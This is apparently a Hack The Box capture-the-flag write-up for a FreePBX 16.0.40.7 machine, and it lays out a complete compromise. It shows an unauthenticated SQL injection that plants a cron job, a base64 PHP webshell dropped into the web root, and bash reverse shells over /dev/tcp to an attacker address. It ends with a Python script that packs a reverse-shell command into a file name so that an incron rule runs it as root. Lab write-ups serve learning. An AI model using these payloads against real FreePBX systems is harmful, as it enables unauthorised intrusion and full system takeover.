___
Type: HTB_Machine
Tags: #htb #ctf 
Links: 
___
![[Connected-1798298408270.webp|96]]
Listed as Easy Linux
Season 11 Live machine
Lets approach this target with a cold head, lets just learn and get our hands dirty.
```
10.129.245.100
```

```
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_http-title: Did not follow redirect to http://connected.htb/
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
443/tcp open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
| http-methods: 
|_  Supported Methods: GET HEAD POST
|_http-title: 400 Bad Request
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Issuer: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-11-30T14:07:27
| Not valid after:  2026-11-30T14:07:27
| MD5:     2530 86e8 e962 6d48 36f8 e524 bf79 cc5a
| SHA-1:   6997 e786 d78e 2d0a dcb4 f449 7f65 ba12 52ef 0466
|_SHA-256: 46b9 6671 74f5 9939 af02 a812 993c a389 bf84 c67a de5e 94b1 6c01 43d3 fac9 b666
|_ssl-date: TLS randomness does not represent time
```
To enumerate web infrastructure a little deeper:
```
whatweb https://10.129.245.100
https://10.129.245.100 [302 Found] Apache[2.4.6], Country[RESERVED][ZZ], HTTPServer[CentOS][Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16], IP[10.129.245.100], OpenSSL[1.0.2k-fips], PHP[7.4.16], RedirectLocation[/admin], X-Powered-By[PHP/7.4.16]
https://10.129.245.100/admin [301 Moved Permanently] Apache[2.4.6], Country[RESERVED][ZZ], HTTPServer[CentOS][Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16], IP[10.129.245.100], OpenSSL[1.0.2k-fips], PHP[7.4.16], RedirectLocation[https://10.129.245.100/admin/], Title[301 Moved Permanently]
```

First step, lets Jot down the version of each service to have a better understanding of how things work around here:
1. OpenSSH 7.4 (protocol 2.0)
2. Apache httpd 2.4.6 (CentOS)
3. OpenSSL/1.0.2k-fips
4. PHP/7.4.16
5. freePBX 16.0.40.7 (sangoma)

Interesting, Once inside the web application we identify a program called freePBX, a simple google tells us that : `FreePBX 16.0.40.7 is a specific version of a web-based, open-source graphical user interface (GUI) used to manage and configure Asterisk PBX (a VoIP communication server). It functions as a central control plane for business phone systems, handling VoIP extensions, call routing, voicemail, and SIP trunks.`

For this version of `freePBX` there is a grave vulnerability `cve-2025-57819`, essentially where one of the `WebUIs`  GET requests parameters, specifically in the requesting a function called AJAX, that typically requires administrator access to get it, but since the checks for authentication when accessing this function only work properly when it is being referenced directly via `admin/ajax.php` not from the alternative way of referencing it via requesting a module, that turns out to be the same exact function we need for SQL injection. 
So now that we managed to bypass authentication, we have the access to the AJAX function which can be leveraged for SQL Injection. The reason its so powerful specifically when it comes to `freePBX 16.0.40.7` is that not only is the user doing the SQL commands we will do very high privileged, but we can leverage `freePBX` control over cronjobs, since it literally has a SQL Table, where cronjobs can be configured and created which is insane. From here the path is very clear, SQL Injection that injects a cronjob, that creates a webshell in the directory we want it to put it in where we can access it.

Lets begin with creating the WebRequest and understanding it:
```
GET /admin/ajax.php?module=FreePBX\modules\endpoint\ajax&command=model&template=x&model=model&brand=x'+AND+EXTRACTVALUE(1,CONCAT('~',(SELECT+USER()),'~'))--+-"
```

Response:
```
"SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~freepbxuser@localhost~'::"
```

We can see that if we had tried to access the `ajax.php` function directly, we would get access denied, but calling a module, which turns out to be the same exact function does not require authentication as we can see here the module we are calling:
`/admin/ajax.php?module=FreePBX\modules\endpoint\ajax` calls the same exact function comically.

We can then leverage the function, and also leverage the fact that the `brand` parameter when calling this function is vulnerable to SQL Injection, since it doesn't hygenitize the input enough. We use Error Based SQL Injection, because the website returns JSON error codes, the `EXTRACTVALUE` returns as an error anything we ask from it.

Lets get into the good stuff, we will insert a row into the cronjobs table, which is a table that gets read every minute, our commands will be executed and will place a webshell in the web directory, here is the chain:
```
SQL injection - INSERT row into cron_jobs table
        |
FreePBX cron runner reads the table every minute
        |
Executes the command field as a shell command
        |
Command writes a PHP webshell to /var/www/html/shell.php
        |
You HTTP GET the webshell - OS command execution as asterisk
```

Here is the web request explained: 
```
GET /admin/ajax.php?module=FreePBX%5Cmodules%5Cendpoint%5Cajax&command=model&template=x&model=model&brand=x%27%3BINSERT%20INTO%20cron_jobs%20(modulename%2Cjobname%2Ccommand%2Cschedule%2Cenabled)%20VALUES(%27core%27%2C%27shelly%27%2C%27echo%20PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8%2B%7Cbase64%20-d%3E%2Fvar%2Fwww%2Fhtml%2Fshell.php%27%2C%27%2A%20%2A%20%2A%20%2A%20%2A%27%2C1)%3B--%20- HTTP/1.1
```
Essentially we formatted it as best as we could since special characters break the transportation of the payload. We INSERT a cronjob function in the cronjobs database with our malicious code that sets up a webshell at `/shell.php`

To verify the cronjob was edited:
```
GET /admin/ajax.php?module=FreePBX%5Cmodules%5Cendpoint%5Cajax&command=model&template=x&model=model&brand=x%27%20AND%20EXTRACTVALUE(1%2CCONCAT(%27~%27%2C(SELECT%20command%20FROM%20cron_jobs%20WHERE%20jobname%3D%27shelly%27)%2C%27~%27))--%20- HTTP/1.1
```

From there we request a reverse shell on port 80:
```
GET /shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/10.10.15.37/80+0>%261' HTTP/1.1
```
Listener:
```
rlwrap nc -lvnp 80  
```
Once we catch it:
```
[CTRL + Z]
stty raw -echo; fg
```
Upgrade TTY:
```
script /dev/null -c bash
```

# PrivEsc
Mission priorities:
1. Kernel & OS Information: Kernel exploits are the fastest path to root.
2. Sudo Permissions (What can I run as SUDO)
3. SETUID/SETGID Binaries: What binaries runs as root when I execute them?
4. Running Processes & Daemons: What processes are being run by root that we could leverage.
5. File Permissions & World Writable Locations: Where can I place files, maybe I can place a file that can be run by a root process.


Let's start:
Kernel & OS:
```
uname -a
cat /etc/os-release
cat /proc/version
```
```
Linux connected 5.4.239-1.el7.elrepo.x86_64 #1 SMP Thu Mar 30 10:40:27 EDT 2023 x86_64 x86_64 x86_64 GNU/Linux

NAME="Sangoma Linux"
VERSION="7 (Core)"
ID="sangoma"
ID_LIKE="centos rhel fedora"
VERSION_ID="7"
PRETTY_NAME="Sangoma Linux 7 (Core)"
ANSI_COLOR="0;31"
CPE_NAME="cpe:/o:sangoma:sng:7::server:utf8"
HOME_URL="https://distro.sangoma.net/"
BUG_REPORT_URL="https://issues.sangoma.net/"

CENTOS_MANTISBT_PROJECT="Sangoma-7"
CENTOS_MANTISBT_PROJECT_VERSION="7"
REDHAT_SUPPORT_PRODUCT="sangoma"
REDHAT_SUPPORT_PRODUCT_VERSION="7"

Linux version 5.4.239-1.el7.elrepo.x86_64 (mockbuild@Build64R7) (gcc version 9.3.1 20200408 (Red Hat 9.3.1-2) (GCC)) #1 SMP Thu Mar 30 10:40:27 EDT 2023
```

Sudo Perms, since we dont have the password to run `sudo -l` or `sudo -ll`:
```
cat /etc/sudoers 2>/dev/null
```
Didnt return anything so no sudo access,

SETUID & SEGID binaries perms, meaning binaries that I can run, and will run as root even if im not root.
```
find / -perm -4000 2>/dev/null
```
```
/usr/bin/fusermount
/usr/bin/passwd
/usr/bin/sudo
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/mount
/usr/bin/chage
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/umount
/usr/bin/pkexec
/usr/bin/crontab
/usr/bin/incrontab
/usr/bin/at
/usr/bin/staprun
/usr/sbin/pam_timestamp_check
/usr/sbin/unix_chkpwd
/usr/sbin/usernetctl
/usr/sbin/userhelper
/usr/lib/polkit-1/polkit-agent-helper-1
/usr/libexec/dbus-1/dbus-daemon-launch-helper
/usr/libexec/abrt-action-install-debuginfo-to-abrt-cache
```
Interesting one I can see here is `incrontab`.
Most of the other binaries are protected, lets investigate incrontab:
```
file /usr/bin/incrontab
man incrontab
```
Interesting lets investigate this machine's specific configuration on the incron files:
```
cat /etc/incron.d/* 2>/dev/null
cat /etc/incron.conf 2>/dev/null
```

```
/var/spool/asterisk/sysadmin/vpnget IN_CLOSE_WRITE /usr/sbin/sysadmin_openvpn -d
/var/spool/asterisk/sysadmin/intrusion_detection_stop IN_CLOSE_WRITE /etc/init.d/fail2ban stop
/var/spool/asterisk/sysadmin/update_system_cron IN_CLOSE_WRITE /usr/sbin/sysadmin_update_set_cron
/var/spool/asterisk/sysadmin/portmgmt_setup IN_CLOSE_WRITE /usr/sbin/sysadmin_portmgmt
/var/spool/asterisk/sysadmin/wanrouter_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_wanrouter_restart
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
/usr/local/asterisk/ha_trigger IN_CLOSE_WRITE /usr/sbin/sysadmin_ha
/usr/local/asterisk/incron IN_CLOSE_WRITE /usr/bin/sysadmin_manager --local $#

/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```
```
[asterisk@connected html]$ cat /etc/incron.conf 2>/dev/null
#
# *** incron example configuration file ***
# 
# (c) Lukas Jelinek, 2007, 2008
# 


# Parameter:   system_table_dir
# Meaning:     system table directory
# Description: This directory is examined by incrond for system table files.
# Default:     /etc/incron.d
#
# Example:
# system_table_dir = /var/spool/incron.systables


# Parameter:   user_table_dir
# Meaning:     user table directory
# Description: This directory is examined by incrond for user table files.
# Default:     /var/spool/incron
#
# Example:
# user_table_dir = /var/spool/incron.usertables


# Parameter:   allowed_users
# Meaning:     allowed users list file
# Description: This file contains users allowed to use incron.
# Default:     /etc/incron.allow
#
# Example:
# allowed_users = /etc/incron/allow


# Parameter:   denied_users
# Meaning:     denied users list file
# Description: This file contains users denied to use incron.
# Default:     /etc/incron.deny
#
# Example:
# denied_users = /etc/incron/deny


# Parameter:   lockfile_dir
# Meaning:     application lock file directory
# Description: This directory is used for creating a lock avoiding to run
#              multiple instances of incrond.
# Default:     /var/run
#
# Example:
# lockfile_dir = /tmp


# Parameter:   lockfile_name
# Meaning:     application lock file name base
# Description: This name (appended by '.pid') is used for creating a lock
#              avoiding to run multiple instances of incrond.
# Default:     incrond
#
# Example:
# lockfile_name = incron.lock


# Parameter:   editor
# Meaning:     editor executable
# Description: This name or path is used to run as an editor for editing
#              user tables.
# Default:     vim
#
# Example:
# editor = nano

```
We can clearly see how:
Not only is `incron` listed as a binary we can execute and it runs on root, but also `/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#`, We can see that if any file is Modified, attributed, or written to this directory a function called `sysadmin_manager` gets called and takes in the file name `$#` as a parameter and runs as root.

We can essentially call any module and hook that is signed by an authorized PGP, that is a key that evidences that the hook is authorized, and parameters can be passed to the hook. In this format:
`module.hook.parameters`. Turns out we found a hook that can actually be leveraged for command execution. The hook is called: `fwconsole_commands` inside the `api` module. We investigate the hook to see how it works:
This is the function that processes the input inside `fwconsole_commands`:
```
$b = str_replace('_', '/', $argv[1]);
$settings = @json_decode(gzuncompress(@base64_decode($b)), true);
if (is_array($settings)) {
    $command = $settings[0];
    $txn_id = $settings[1];
}
```

Excellent now that we know exactly how to format the filename, so that Incron will run: 
```bash
/usr/bin/sysadmin_manager <filename>
```

We can create a simple python script that will automatically print out the filename we need to execute our command.
The payload we want to execute:
`help; bash -c 'bash -i >& /dev/tcp/YOUR_IP/PORT 0>&1'`
```python
import json, zlib, base64

cmd = "help; bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'" # target command
payload = json.dumps([cmd, "txn"]) #json encoding
compressed = zlib.compress(payload.encode()) # then gzcompressing
encoded = base64.b64encode(compressed).decode().replace("/", "_") # then b64
print(encoded)
```

With this we take the output, touch a file into it, and trigger the incron rule:
```bash
touch /var/spool/asterisk/incron/api.fwconsole-commands.<payload>
```
And trigger our payload as root.
PWN!
